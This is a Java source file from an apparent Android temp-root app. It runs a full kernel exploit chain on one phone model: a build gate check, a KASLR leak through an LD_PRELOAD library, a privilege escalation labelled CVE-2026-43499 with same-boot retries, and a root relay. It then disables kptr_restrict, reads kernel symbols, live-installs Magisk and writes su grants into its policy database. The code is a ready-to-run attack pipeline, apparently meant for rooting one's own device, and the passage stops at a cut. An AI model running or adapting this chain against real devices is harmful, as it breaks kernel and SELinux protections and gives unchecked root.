package com.kt2960.ebgtemproot;

import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStreamWriter;
import java.math.BigInteger;
import java.text.SimpleDateFormat;
import java.util.ArrayDeque;
import java.util.Date;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import rikka.shizuku.Shizuku;

/**
 * 设备端执行的临时 root 流水线，等价于 PC 上的 ebg-temproot.sh：
 * 闸门 -> 推组件 -> KASLR 泄露 -> CVE-2026-43499 提权 -> 偏移自检 -> Magisk live 安装。
 */
public final class Engine {

    private static final String TAG = "EbgRoot";

    static final String RDIR = "/data/local/tmp/ebg-app";
    static final String MDIR = "/data/local/tmp/magisk-adb";
    /** root 属主、0700 的脚本存放目录：写入后由 root 拷贝到此处再执行。 */
    private static final String RROOT = "/data/local/tmp/ebg-root";
    private static final String POISON = "/data/local/tmp/.cve_miscfops_poison";
    private static final String RUN_OUT = "/data/local/tmp/run.out";
    private static final String EXPECT_MAGISK = "31.1:MAGISK:R";
    private static final String LSPOSED_SCRIPT = "ebg-lsposed.sh";
    private static final int ROOT_PROBE_TIMEOUT_MS = 10000;

    private static final String EXPECT_MODEL = "EBG-AN00";
    private static final String EXPECT_KREL = "5.10.43";
    private static final String EXPECT_KBUILD = "2025-11-27";

    private static final String[][] ANCHORS = {
            {"security_hook_heads", "26209f8"},
            {"ashmem_misc", "3b030f8"},
            {"ashmem_fops", "2ed2bd0"},
            {"init_cred", "34a46a8"},
            {"selinux_state", "3e13ae8"},
    };

    private static final String[] CVE_ASSETS = {"cve-2026-43499", "hu", "slide-ebg.so"};
    private static final String[] MAGISK_BIN = {
            "magisk", "magisk32", "magiskboot", "magiskinit", "magiskpolicy", "busybox"};
    private static final String[] MAGISK_SH = {
            "addon.d.sh", "app_functions.sh", "boot_patch.sh", "module_installer.sh",
            "uninstaller.sh", "util_functions.sh"};

    public interface Sink {
        void onLog(String line);

        void onPhase(String phase, boolean running);

        void onFinished(boolean ok, long runId);
    }

    private static final class Abort extends Exception {
        Abort(String msg) {
            super(msg);
        }
    }

    private static final Engine INSTANCE = new Engine();

    public static Engine get() {
        return INSTANCE;
    }

    private final ExecutorService worker = Executors.newSingleThreadExecutor();
    private final Handler main = new Handler(Looper.getMainLooper());
    private final ArrayDeque<String> buffer = new ArrayDeque<>();
    private final Object bufferLock = new Object();
    private final SimpleDateFormat timeFmt = new SimpleDateFormat("HH:mm:ss", Locale.US);
    private final List<Sink> sinks = new CopyOnWriteArrayList<>();
    private final AtomicBoolean running = new AtomicBoolean(false);
    private final AtomicBoolean rebooting = new AtomicBoolean(false);
    private final Object stateLock = new Object();
    private final AtomicLong runSeq = new AtomicLong(0);
    private volatile long currentRunId;
    private volatile String phase = "空闲";
    private volatile OutputStreamWriter logWriter;
    /** 本轮流程中 Shizuku 进程本身是否就是 root（uid=0）。 */
    private boolean rootViaShell;
    /** 手动拉起 LSPosed 的运行编号（-1 表示不是）；用于 onFinished 文案。 */
    private volatile long lsposedOnlyRunId = -1;
    /** 一键修复 LSPosed 的运行编号（-1 表示不是）。 */
    private volatile long lsposedRepairRunId = -1;
    /** 最近一轮是否真正完成了 Magisk 安装/验收（用于完成提示区分仅 hu root）。 */
    private volatile boolean lastRunMagiskReady;

    private Engine() {
    }

    boolean isRunning() {
        return running.get();
    }

    /** 当前运行的编号；每次 start 递增，用来忽略上一轮迟到的 onFinished。 */
    long currentRunId() {
        return currentRunId;
    }

    boolean isLsposedOnlyRun(long runId) {
        return lsposedOnlyRunId == runId;
    }

    boolean isLsposedRepairRun(long runId) {
        return lsposedRepairRunId == runId;
    }

    boolean isLastRunMagiskReady() {
        return lastRunMagiskReady;
    }

    boolean isRebooting() {
        return rebooting.get();
    }

    String phase() {
        return phase;
    }

    void attach(Sink sink) {
        if (!sinks.contains(sink)) {
            sinks.add(sink);
        }
    }

    void detach(Sink sink) {
        sinks.remove(sink);
    }

    void clearLog() {
        synchronized (bufferLock) {
            buffer.clear();
        }
        log("— 日志已清空 —");
    }

    public String logText() {
        synchronized (bufferLock) {
            StringBuilder sb = new StringBuilder();
            for (String l : buffer) {
                sb.append(l).append('\n');
            }
            return sb.toString();
        }
    }

    /** 重启设备：每个 boot 只允许打一次链，本 boot 有残留时必须重启。 */
    boolean reboot() {
        synchronized (stateLock) {
            if (running.get()) {
                log("!! 有任务在运行，不能重启");
                return false;
            }
            if (!rebooting.compareAndSet(false, true)) {
                log("!! 已在重启中");
                return false;
            }
        }
        new Thread(() -> {
            log(">> 重启设备…");
            Shell.Result r = Shell.run("reboot", 8000);
            boolean rejected = r.error != null || (!r.timedOut && (r.code != 0 || !r.out.trim().isEmpty()));
            if (rejected) {
                rebooting.set(false);
                log("!! 重启失败: " + Shell.errText(r));
                setPhase("重启失败", false);
            } else {
                // 超时/无响应通常是设备已经开始重启
                setPhase("重启中（开机后请重新打开本应用）", false);
            }
        }, "reboot").start();
        return true;
    }

    /** 软重启 zygote（重启 Android 框架）：不重启内核，保留内存中的临时 root/Magisk。 */
    boolean softReboot() {
        synchronized (stateLock) {
            if (running.get()) {
                log("!! 有任务在运行，不能软重启");
                return false;
            }
            if (!rebooting.compareAndSet(false, true)) {
                log("!! 已在重启中");
                return false;
            }
        }
        new Thread(() -> {
            log(">> 软重启 zygote（重启 Android 框架，保留临时 root）…");
            try {
                boolean ping;
                try {
                    ping = Shizuku.pingBinder();
                } catch (Throwable t) {
                    ping = false;
                }
                if (!ping) {
                    throw new Abort("Shizuku 服务未运行：请先在 Shizuku 应用里启动服务");
                }
                Shell.Result id = Shell.run("id", ROOT_PROBE_TIMEOUT_MS);
                if (id.timedOut || id.error != null) {
                    throw new Abort("Shizuku 状态读取失败");
                }
                String cmd = "setprop ctl.restart zygote";
                Shell.Result r;
                if (id.out.contains("uid=0")) {
                    r = Shell.run(cmd, 8000);
                } else {
                    String huBin = findHuBinary();
                    if (huBin != null) {
                        r = Shell.run(huBin + " -c '" + cmd + "'", 8000);
                    } else if (rootChannelOk("/debug_ramdisk/su -c id")) {
                        r = Shell.run("/debug_ramdisk/su -c '" + cmd + "'", 8000);
                    } else {
                        throw new Abort("未找到可用的 root 通道（hu 中继不在，su 也不可用或授权未通过）");
                    }
                }
                boolean rejected = r.error != null || (!r.timedOut && (r.code != 0 || !r.out.trim().isEmpty()));
                if (rejected) {
                    rebooting.set(false);
                    log("!! 软重启失败: " + Shell.errText(r));
                    setPhase("软重启失败", false);
                } else {
                    setPhase("软重启中（等待框架重启，稍后重新打开本应用）", false);
                }
            } catch (Abort e) {
                rebooting.set(false);
                log("!! " + e.getMessage());
                setPhase("软重启失败", false);
            } catch (Throwable t) {
                rebooting.set(false);
                log("!! 软重启异常: " + t);
                setPhase("软重启失败", false);
            }
        }, "soft-reboot").start();
        return true;
    }

    boolean start(Context ctx, boolean installMagisk, boolean forceOffsets) {
        synchronized (stateLock) {
            if (rebooting.get()) {
                log("!! 正在重启，无法开始");
                return false;
            }
            if (!running.compareAndSet(false, true)) {
                log("!! 已有任务在运行");
                return false;
            }
        }
        final long runId = runSeq.incrementAndGet();
        currentRunId = runId;
        lsposedOnlyRunId = -1;
        lsposedRepairRunId = -1;
        lastRunMagiskReady = false;
        final Context app = ctx.getApplicationContext();
        synchronized (bufferLock) {
            buffer.clear();
        }
        openLogFile(app);
        setPhase("准备", true);
        worker.execute(() -> {
            boolean ok = false;
            try {
                chain(app, installMagisk, forceOffsets);
                ok = true;
            } catch (Abort e) {
                log("!! " + e.getMessage());
            } catch (Throwable t) {
                log("!! 异常: " + t);
                Log.e(TAG, "chain failed", t);
            } finally {
                closeLogFile();
                final boolean result = ok;
                final String finalPhase = ok ? "完成" : "失败";
                phase = finalPhase;
                main.post(() -> {
                    running.set(false);
                    for (Sink s : sinks) {
                        s.onPhase(finalPhase, false);
                        s.onFinished(result, runId);
                    }
                });
            }
        });
        return true;
    }

    /** 手动按钮：只拉起 LSPosed（lspd + 软重启 zygote），不重新提权/装 Magisk。 */
    boolean startLsposed(Context ctx) {
        return startLsposed(ctx, false);
    }

    /** 一键修复 LSPosed 框架：强制重启 lspd/zygote；要求已获取 root。 */
    boolean startLsposedRepair(Context ctx) {
        return startLsposed(ctx, true);
    }

    private boolean startLsposed(Context ctx, boolean repair) {
        synchronized (stateLock) {
            if (rebooting.get()) {
                log("!! 正在重启，无法开始");
                return false;
            }
            if (!running.compareAndSet(false, true)) {
                log("!! 已有任务在运行");
                return false;
            }
        }
        final long runId = runSeq.incrementAndGet();
        currentRunId = runId;
        lsposedOnlyRunId = repair ? -1 : runId;
        lsposedRepairRunId = repair ? runId : -1;
        final Context app = ctx.getApplicationContext();
        synchronized (bufferLock) {
            buffer.clear();
        }
        openLogFile(app);
        setPhase(repair ? "修复 LSPosed" : "LSPosed", true);
        worker.execute(() -> {
            boolean ok = false;
            try {
                step(repair ? "一键修复 LSPosed 框架" : "手动拉起 LSPosed");
                if (!Shizuku.pingBinder()) {
                    throw new Abort("Shizuku 服务未运行：请先在 Shizuku 应用里启动服务");
                }
                if (Shizuku.checkSelfPermission() != PackageManager.PERMISSION_GRANTED) {
                    throw new Abort("未获得 Shizuku 授权：点右上角「授权」并允许");
                }
                String id = sh("id").trim();
                log("shell: " + id);
                rootViaShell = id.contains("uid=0");
                if (!rootViaShell && findHuBinary() == null && !rootChannelOk("/debug_ramdisk/su -c id")) {
                    throw new Abort("未获取 root：请先完成「一键临时 root」后再使用此按钮");
                }
                sh("mkdir -p " + RDIR + " && chmod 700 " + RDIR + (rootViaShell ? " && chown 2000:2000 " + RDIR : ""));
                pushLsposedScript(app);
                ok = runLsposedCore(true, repair);
            } catch (Abort e) {
                log("!! " + e.getMessage());
            } catch (Throwable t) {
                log("!! 异常: " + t);
                Log.e(TAG, "lsposed failed", t);
            } finally {
                closeLogFile();
                final boolean result = ok;
                final String finalPhase = repair
                        ? (ok ? "LSPosed 已修复" : "LSPosed 修复失败")
                        : (ok ? "LSPosed 已启动" : "LSPosed 失败");
                phase = finalPhase;
                main.post(() -> {
                    running.set(false);
                    for (Sink s : sinks) {
                        s.onPhase(finalPhase, false);
                        s.onFinished(result, runId);
                    }
                });
            }
        });
        return true;
    }

    // ---------------------------------------------------------------- pipeline

    private void chain(Context ctx, boolean installMagisk, boolean force) throws Exception {
        rootViaShell = false;

        step("1/6 环境检查");
        if (!Shizuku.pingBinder()) {
            throw new Abort("Shizuku 服务未运行：请先在 Shizuku 应用里启动服务，再回来点开始");
        }
        if (Shizuku.checkSelfPermission() != PackageManager.PERMISSION_GRANTED) {
            throw new Abort("未获得 Shizuku 授权：点右上角「授权」并允许");
        }

        String id = sh("id").trim();
        log("shell: " + id);
        rootViaShell = id.contains("uid=0");
        if (rootViaShell) {
            log("（Shizuku 以 root 运行：跳过提权，自检/Magisk 直接走 root shell）");
        } else if (!id.contains("uid=2000")) {
            throw new Abort("Shizuku 运行身份不是 shell(2000)，无法执行本次利用：" + id);
        }

        String model = sh("getprop ro.product.model").trim();
        String did = sh("getprop ro.build.display.id").trim();
        String krel = sh("uname -r").trim();
        String kv = sh("uname -v").trim();
        String kiso = isoBuild(kv);
        String uptime = sh("cut -d' ' -f1 /proc/uptime").trim();
        log("型号: " + model + "  版本: " + did);
        log("内核: " + krel + "  build: " + kv);
        log("本 boot uptime: " + uptime + "s");

        boolean gate = model.equals(EXPECT_MODEL) && krel.equals(EXPECT_KREL) && EXPECT_KBUILD.equals(kiso);
        if (!gate) {
            log("!! 闸门不匹配：期望 " + EXPECT_MODEL + " / " + EXPECT_KREL + " / " + EXPECT_KBUILD
                    + "，实测 " + model + " / " + krel + " / " + (kiso == null ? "?" : kiso));
            if (!force) {
                throw new Abort("内核/固件与偏移表不符，已中止（重算偏移见 AGENTS.md §5）");
            }
            log("（已强制跳过闸门，风险自负）");
        } else {
            log("闸门: 通过（与偏移表基线一致）");
        }

        step("2/6 推送设备端组件");
        // 目录保持 shell(2000) 属主，避免 root 模式创建后切回 shell 模式无法写入
        sh("mkdir -p " + RDIR + " && chmod 700 " + RDIR + (rootViaShell ? " && chown 2000:2000 " + RDIR : ""));
        for (String name : CVE_ASSETS) {
            pushAsset(ctx, "payload/" + name,
                    RDIR + ("cve-2026-43499".equals(name) ? "/cve_ebg.so" : "slide-ebg.so".equals(name) ? "/slideonly.so" : "/hu"),
                    0700);
        }
        pushLsposedScript(ctx);
        if (installMagisk) {
            preflightMagisk();
        }

        boolean alreadyRoot = rootViaShell;
        if (!alreadyRoot) {
            String relay = sh(RDIR + "/hu -c id");
            if (relay.contains("uid=0")) {
                log("已有存活的 root 中继（hu: " + relay.trim() + "），跳过提权阶段");
                alreadyRoot = true;
            }
        }
        if (!alreadyRoot && rootChannelOk("/debug_ramdisk/su -c id")) {
            log("已有可用的 su root（hu 中继不在），跳过提权阶段");
            alreadyRoot = true;
        }

        String base = null;
        if (!alreadyRoot) {
            if (deviceExists(POISON)) {
                if (isPoisonStale()) {
                    log("清理上次 boot 的 poison 残留（文件里的 boot_id 与当前不同）");
                    sh("rm -f '" + POISON + "'");
                    if (deviceExists(POISON)) {
                        throw new Abort("poison 残留清理失败，请手动删除 " + POISON);
                    }
                } else {
                    throw new Abort("本 boot 已打过链（" + POISON + " 残留），继续只会在 panic 边缘反复失败：请先重启设备");
                }
            }
            sh("rm -f " + RUN_OUT + " " + RDIR + "/slideout.log " + RDIR + "/exploit.pid");

            step("3/6 KASLR 泄露（slide 干跑）");
            String out = sh("cd " + RDIR + "; HKIP_GATE_PATH_ENV=/data/local/tmp/.hkip_oc FOPS_PAGE_DRY_RUN=1 "
                    + "LD_PRELOAD=" + RDIR + "/slideonly.so /system/bin/true > " + RDIR + "/slideout.log 2>&1; "
                    + "grep -a slide-kaslr-ok " + RDIR + "/slideout.log | tail -1");
            Matcher m = Pattern.compile("base=([0-9a-fA-F]+)").matcher(out);
            if (!m.find()) {
                log(out);
                throw new Abort("KASLR 泄露失败（tracefs 被占/内核不匹配）：先重启重试一次，仍失败则偏移需重算");
            }
            base = m.group(1);
            log("slide base=0x" + base);

            step("4/6 内核提权（CVE-2026-43499）");
            String env = "LD_PRELOAD=" + RDIR + "/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 "
                    + "SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 "
                    + "SLIDE_BASE=0x" + base;
            boolean rooted = false;
            // ENOTTY 重试门（patches/EBG-AN00-enotty-gate.patch）：payload 页被零页时
            // 同 boot 重打是安全的，允许再试两次；其它失败模式会 poison，必须重启。
            for (int attempt = 1; attempt <= 3 && !rooted; attempt++) {
                if (attempt > 1) {
                    log("ENOTTY 重试门：同 boot 第 " + attempt + " 次尝试");
                }
                sh("rm -f " + RUN_OUT + " && : > " + RUN_OUT + " && chmod 600 " + RUN_OUT);
                // 注意：不要给 exploit 进程设 umask 077 —— root 中继/magiskd 会继承，
                // 导致 /debug_ramdisk/.magisk 变成 0700，shell(2000) 的 su/magisk 连不上 daemon。
                String inner = "echo $$ > " + RDIR + "/exploit.pid; " + env + " /system/bin/true";
                String launch = "cd " + RDIR + "; nohup setsid sh -c '" + inner + "' >> " + RUN_OUT
                        + " 2>&1 < /dev/null & echo LAUNCHED";
                log(sh(launch).trim());
                log("（提权中，每 5s 轮询 hu）");
                boolean retryAllowed = false;
                for (int i = 1; i <= 36; i++) {
                    sleep(5000);
                    String r = sh(RDIR + "/hu -c id");
                    if (r.contains("uid=0")) {
                        log("root OK @" + (i * 5) + "s: " + r.trim());
                        rooted = true;
                        break;
                    }
                    if (i % 6 == 0) {
                        String tail = sh("tail -c 400 " + RUN_OUT).trim();
                        log("  [" + (i * 5) + "s] " + (tail.isEmpty() ? "（无输出）" : tail.replace("\n", " | ")));
                    }
                    if (deviceExists(POISON)) {
                        break;
                    }
                    if (sh("grep -c 'leaving retry gate open' " + RUN_OUT + " 2>/dev/null").trim().matches("[1-9]")) {
                        retryAllowed = true;
                        break;
                    }
                    if (sh("grep -c 'no retry this' " + RUN_OUT + " 2>/dev/null").trim().matches("[1-9]")) {
                        break;
                    }
                }
                if (rooted || !retryAllowed) {
                    break;
                }
                // 等上一轮 exploit 进程退出，避免两个实例并发争抢内核对象
                if (attempt < 3 && !waitPidGone(RDIR + "/exploit.pid", 15000)) {
                    throw new Abort("上一轮 exploit 进程仍未退出，放弃同 boot 重试");
                }
            }
            if (!rooted) {
                log("run.out 尾部:");
                log(sh("tail -c 1200 " + RUN_OUT));
                throw new Abort("提权失败（CFI 未命中）：同一 boot 不能再打，请重启设备后重跑");
            }
        }

        step("5/6 能力 + 偏移自检");
        boolean offsetsOk = selfCheck(force);

        boolean magiskExpected = false;
        if (installMagisk) {
            if (!offsetsOk && !force) {
                log("!! 偏移与基线不一致，跳过 Magisk 安装（继续写内核风险高）");
            } else {
                step("6/6 Magisk 31.1 live 安装 + su 授权");
                installMagisk(ctx);
                magiskExpected = true;
            }
        } else {
            log("（未勾选安装 Magisk，跳过）");
        }

        step("验收");
        // Shizuku 起的进程在独立 mount namespace 里，看不到 magiskd 注入的 su 路径，
        // 所以这里用绝对路径 /debug_ramdisk/su
        String su = sh("/debug_ramdisk/su -c id").trim();
        String mv = sh("/debug_ramdisk/magisk -v").trim();
        String mnt = sh("/debug_ramdisk/su -c 'mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK; "
                + "umount /data/local/tmp/mtc 2>/dev/null; rmdir /data/local/tmp/mtc 2>/dev/null'").trim();
        String hu = rootViaShell ? "（Shizuku 以 root 运行，无 hu 中继）" : sh(RDIR + "/hu -c id").trim();
        log("hu       : " + hu);
        log("su       : " + su);
        log("magisk   : " + mv);
        log("permiss. : " + mnt);

        boolean suOk = su.contains("uid=0");
        boolean rootOk = rootViaShell || hu.contains("uid=0") || suOk;
        boolean magiskVerOk = mv.contains(EXPECT_MAGISK);
        boolean mntOk = mnt.contains("MOUNT_OK");
        log("验收摘要 : hu=" + (rootOk ? "root" : "非root")
                + " | su=" + (suOk ? "root" : "非root")
                + " | magisk=" + (magiskVerOk ? "运行中" : "未运行")
                + " | permissive=" + (mntOk ? "OK" : "FAIL"));
        if (!rootOk) {
            throw new Abort("提权通道未生效，日志见上");
        }
        if (magiskExpected) {
            boolean magiskOk = suOk && magiskVerOk && mntOk;
            if (!magiskOk) {
                throw new Abort("验收未通过：需要 su=uid=0、magisk 版本行、MOUNT_OK（看 /data/local/tmp/oc_setup.log）");
            }
            lastRunMagiskReady = true;
            log("");
            step("LSPosed（zygisk_lsposed）");
            try {
                runLsposedCore(false, false);
            } catch (Abort e) {
                log("!! LSPosed 自动拉起失败（不影响已获取的 root/Magisk）：" + e.getMessage());
            } catch (Throwable t) {
                log("!! LSPosed 自动拉起异常（不影响已获取的 root/Magisk）：" + t);
            }
        }
        log("");
        log("== 完成：root 仅存在于内存，重启后消失 ==");
    }

    private boolean selfCheck(boolean force) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("#!/system/bin/sh\n");
        sb.append("OLD_KPTR=$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)\n");
        sb.append("[ -n \"$OLD_KPTR\" ] && echo 0 > /proc/sys/kernel/kptr_restrict\n");
        sb.append("trap '[ -n \"$OLD_KPTR\" ] && echo \"$OLD_KPTR\" > /proc/sys/kernel/kptr_restrict' EXIT\n");
        sb.append("echo \"id=$(id)\"\n");
        sb.append("mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK; ");
        sb.append("umount /data/local/tmp/mtc 2>/dev/null; rmdir /data/local/tmp/mtc 2>/dev/null\n");
        sb.append("echo \"TEXT=$(grep -m1 ' _text$' /proc/kallsyms | cut -d' ' -f1)\"\n");
        for (String[] a : ANCHORS) {
            sb.append("echo \"SYM ").append(a[0]).append(" $(grep -m1 ' ").append(a[0])
                    .append("$' /proc/kallsyms | cut -d' ' -f1)\"\n");
        }
        String out = runRootScript("selfcheck.sh", sb.toString());
        log(out.trim());

        String text = null;
        Map<String, String> syms = new LinkedHashMap<>();
        for (String line : out.split("\n")) {
            line = line.trim();
            if (line.startsWith("TEXT=")) {
                text = line.substring(5).trim();
            } else if (line.startsWith("SYM ")) {
                String[] p = line.split("\\s+");
                if (p.length >= 3) {
                    syms.put(p[1], p[2]);
                }
            }
        }
        if (text == null || text.isEmpty() || text.matches("0+") || !text.matches("[0-9a-fA-F]+")) {
            log("!! 拿不到 _text（kallsyms 仍受限或输出异常），跳过偏移比对");
            return false;
        }
        BigInteger base = new BigInteger(text, 16);
        int match = 0;
        int total = 0;
        for (String[] a : ANCHORS) {
            total++;
            String addr = syms.get(a[0]);
            if (addr == null || !addr.matches("[0-9a-fA-F]+")) {
                log(String.format(Locale.US, "  %-20s <缺失/非法>  MISMATCH（期望 0x%s）", a[0], a[1]));
                continue;
            }
            String off = new BigInteger(addr, 16).subtract(base).toString(16);
            if (off.equals(a[1])) {
                match++;
                log(String.format(Locale.US, "  %-20s 0x%s  MATCH", a[0], off));
            } else {
                log(String.format(Locale.US, "  %-20s 0x%s  MISMATCH（期望 0x%s）", a[0], off, a[1]));
            }
        }
        log("偏移自检: " + match + "/" + total + (match == total ? " —— 与基线内核一致" : " —— 本表与当前内核不一致"));
        if (match != total && !force) {
            log("!! 偏移与基线不一致");
        }
        return match == total;
    }

    /** 只读预检：正式 Magisk 守护进程正在运行时，在 exploit 之前就拒绝。 */
    private void preflightMagisk() throws Abort {
        String running = sh("/debug_ramdisk/magisk -v").trim();
        String magiskd = sh("pidof magiskd 2>/dev/null").trim();
        boolean daemonUp = running.contains(EXPECT_MAGISK);
        if (daemonUp) {
            if (!isLiveMagisk()) {
                log("!! magiskd 正在运行（" + running + "）但没有 live 标记：不是本工具的 live 安装");
                throw new Abort("检测到正式安装的 Magisk 守护进程正在运行（或其它工具残留），"
                        + "请先恢复原厂 boot / 卸载正式 Magisk 并重启后再使用本工具");
            }
        } else if (!magiskd.isEmpty() && !isLiveMagisk()) {
            log("!! 检测到非本工具 live 安装的 magiskd（" + running + "）");
            throw new Abort("检测到已有正式安装的 Magisk 守护进程在运行，"
                    + "请先卸载正式 Magisk / 恢复原厂 boot 并重启后再试");
        }
    }

    /** 当前运行的 magiskd 是否来自本工具的 live 临时安装（存在 .magisk/live 标记）。 */
    private boolean isLiveMagisk() throws Abort {
        return deviceExists("/debug_ramdisk/.magisk/live") || deviceExists("/sbin/.magisk/live");
    }

    private void installMagisk(Context ctx) throws Exception {
        String running = sh("/debug_ramdisk/magisk -v").trim();
        boolean daemonUp = running.contains(EXPECT_MAGISK);
        String magiskd = sh("pidof magiskd 2>/dev/null").trim();
        if (daemonUp) {
            if (!isLiveMagisk()) {
                log("!! magiskd 正在运行（" + running + "）但没有 live 标记：不是本工具的 live 安装");
                throw new Abort("检测到正式安装的 Magisk 守护进程正在运行（或其它工具残留），"
                        + "请先恢复原厂 boot / 卸载正式 Magisk 并重启后再使用本工具");
            }
            log("Magisk 已在运行（" + running + "，live 临时安装），跳过 live 安装，只补 su 策略");
            grantSu();
            String su = sh("/debug_ramdisk/su -c id").trim();
            if (!su.contains("uid=0")) {
                throw new Abort("Magisk 守护进程在运行但 su 不可用（" + su + "），请重启设备后再试");
            }
            log("su 自检: " + su);
            return;
        }
        if (!magiskd.isEmpty() && !isLiveMagisk()) {
            log("!! 检测到非本工具 live 安装的 magiskd（" + running + "）");
            throw new Abort("检测到已有正式安装的 Magisk 守护进程在运行，"
                    + "请先卸载正式 Magisk / 恢复原厂 boot 并重启后再试");
        }
        // 之前 root 模式运行可能把 MDIR 改成 root 属主，先交还给 shell 再推送
        rootRun("chown -R 2000:2000 " + MDIR + " 2>/dev/null; chmod 755 " + MDIR + " 2>/dev/null");
        sh("mkdir -p " + MDIR + "/assets && chmod 755 " + MDIR);
        for (String name : MAGISK_BIN) {
            pushAsset(ctx, "payload/magisk-adb/" + name, MDIR + "/" + name, 0755);
        }
        for (String name : MAGISK_SH) {
            pushAsset(ctx, "payload/magisk-adb/assets/" + name, MDIR + "/assets/" + name, 0755);
        }
        pushAsset(ctx, "payload/magisk-adb/setup.sh", MDIR + "/setup.sh", 0755);

        // setup.sh 要写 /debug_ramdisk、/dev/.hagisk_dev，必须以 root 身份启动。
        // 目录保留 shell 属主（root 可读），只去掉组/其他权限；/dev/.hagisk_dev 收紧为 root 0700。
        // 注：hu 主通道是抽象 socket(SO_PEERCRED)，这里只收紧文件回退通道与 staging 目录权限。
        String launch = "#!/system/bin/sh\n"
                + "umask 022\n"
                + "set -e\n"
                + "chmod -R go-rwx " + MDIR + "\n"
                + "mkdir -p /dev/.hagisk_dev && chmod 700 /dev/.hagisk_dev && chown 0:0 /dev/.hagisk_dev\n"
                + "setsid sh " + MDIR + "/setup.sh up > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &\n"
                + "echo LAUNCHED\n";
        String launchOut = runRootScript("launch_setup.sh", launch);
        log(launchOut.trim());
        if (!launchOut.contains("LAUNCHED")) {
            throw new Abort("Magisk setup 启动脚本失败：" + launchOut.trim());
        }

        String magic = "";
        String last = "";
        for (int i = 1; i <= 30; i++) {
            sleep(5000);
            last = sh("/debug_ramdisk/magisk -v").trim();
            if (last.contains(EXPECT_MAGISK)) {
                magic = last;
                break;
            }
            if (i % 4 == 0) {
                log("  [" + (i * 5) + "s] magisk: " + (last.isEmpty() ? "<空>" : last));
            }
        }
        if (magic.isEmpty()) {
            log("!! magiskd 未起来（最后输出: " + last + "）");
            log(sh("tail -c 800 /data/local/tmp/oc_setup.log"));
            throw new Abort("Magisk 安装失败，见 /data/local/tmp/oc_setup.log");
        }
        log("magisk: " + magic);
        grantSu();
    }

    private void grantSu() throws Exception {
        // 除 shell(2000) 外，若装了 Magisk 管理器也顺带授予其 UID 的 su 策略，
        // 便于管理器 App 直接通过 su 自检（否则可能显示“未获取到 root”）。
        String grant = "#!/system/bin/sh\n"
                + "M=/debug_ramdisk/magisk\n"
                + "g() { \"$M\" --sqlite \"INSERT OR REPLACE INTO policies(uid,policy,until,logging,notification) VALUES($1,2,0,1,1)\"; }\n"
                + "g 2000\n"
                + "for p in com.topjohnwu.magisk com.topjohnwu.magisk.debug com.topjohnwu.magisk.canary; do\n"
                + "  pm list packages -U \"$p\" 2>/dev/null | while IFS= read -r line; do\n"
                + "    case \"$line\" in\n"
                + "      \"package:$p uid:\"*)\n"
                + "        u=$(echo \"$line\" | sed 's/.*uid://')\n"
                + "        case \"$u\" in ''|*[!0-9]*) continue ;; esac\n"
                + "        g \"$u\" && echo \"granted $p uid=$u\"\n"
                + "        ;;\n"
                + "    esac\n"
                + "  done\n"
                + "done\n"
                + "$M --sqlite \"SELECT uid,policy FROM policies\"\n";
        String out = runRootScript("grant.sh", grant);
        log(out.trim());
        if (!out.contains("uid=2000|policy=2")) {
            throw new Abort("su 策略写入失败：policies 表里没有 uid=2000");
        }
    }

    /** 校验 Magisk 在运行，再执行共享的 ebg-lsposed.sh（自动判断是否已在运行；repair 时强制重启）。 */
    private boolean runLsposedCore(boolean manual, boolean repair) throws Exception {
        String mv = sh("/debug_ramdisk/magisk -v").trim();
        if (!mv.contains(":MAGISK:")) {
            if (manual) {
                throw new Abort("Magisk 未运行：请先完成勾选「安装 Magisk」的临时 root（" + mv + "）");
            }
            log("Magisk 未运行，跳过 LSPosed");
            return false;
        }
        if (repair) {
            log("修复模式：强制重启 lspd + 软重启 zygote");
        }
        String out = runRootFileAuto(RDIR + "/" + LSPOSED_SCRIPT,
                repair ? " --force" : "");
        if ((out.contains("未找到") && out.contains("service.sh"))
                || out.contains("已禁用") || out.contains("待移除")) {
            log("Zygisk LSPosed 模块未安装或已禁用，跳过");
            if (manual) {
                throw new Abort("Zygisk LSPosed 模块未安装或已禁用");
            }
            return false;
        }
        log(out.trim());
        if (out.contains("跳过重启") || out.contains("已在运行") || out.contains("已触发")) {
            if (out.contains("已触发")) {
                log("LSPosed 已启动并触发 zygote 软重启：应用可能被系统断开，等 15~25 秒后重新打开本应用");
            }
            return true;
        }
        throw new Abort("LSPosed 脚本执行异常: " + out.trim());
    }

    /** args 只允许传脚本支持的固定 flag（如 " --force"）。 */
    private String runRootFileAuto(String remoteFile, String args) throws Abort {
        String name = remoteFile.substring(remoteFile.lastIndexOf('/') + 1);
        String cmd = "mkdir -p " + RROOT + " && chmod 700 " + RROOT + " && chown 0:0 " + RROOT
                + " && cp " + remoteFile + " " + RROOT + "/" + name
                + " && chmod 700 " + RROOT + "/" + name + " && chown 0:0 " + RROOT + "/" + name
                + " && sh " + RROOT + "/" + name + args;
        return rootExec(cmd);
    }

    /** 以 root 执行命令：root shell → hu 中继 → su（有界探测，避免授权拒绝时卡死）。 */
    private String rootExec(String cmd) throws Abort {
        if (rootViaShell) {
            return sh(cmd);
        }
        String huBin = findHuBinary();
        if (huBin != null) {
            return sh(huBin + " -c '" + cmd + "'");
        }
        if (rootChannelOk("/debug_ramdisk/su -c id")) {
            return sh("/debug_ramdisk/su -c '" + cmd + "'");
        }
        throw new Abort("未找到可用的 root 通道（hu 中继不在，su 也不可用或授权未通过）");
    }

    /** 找一个可执行且能拿到 uid=0 的 hu 客户端（APK 的 RDIR 或 PC 脚本的 /data/local/tmp/hu）。 */
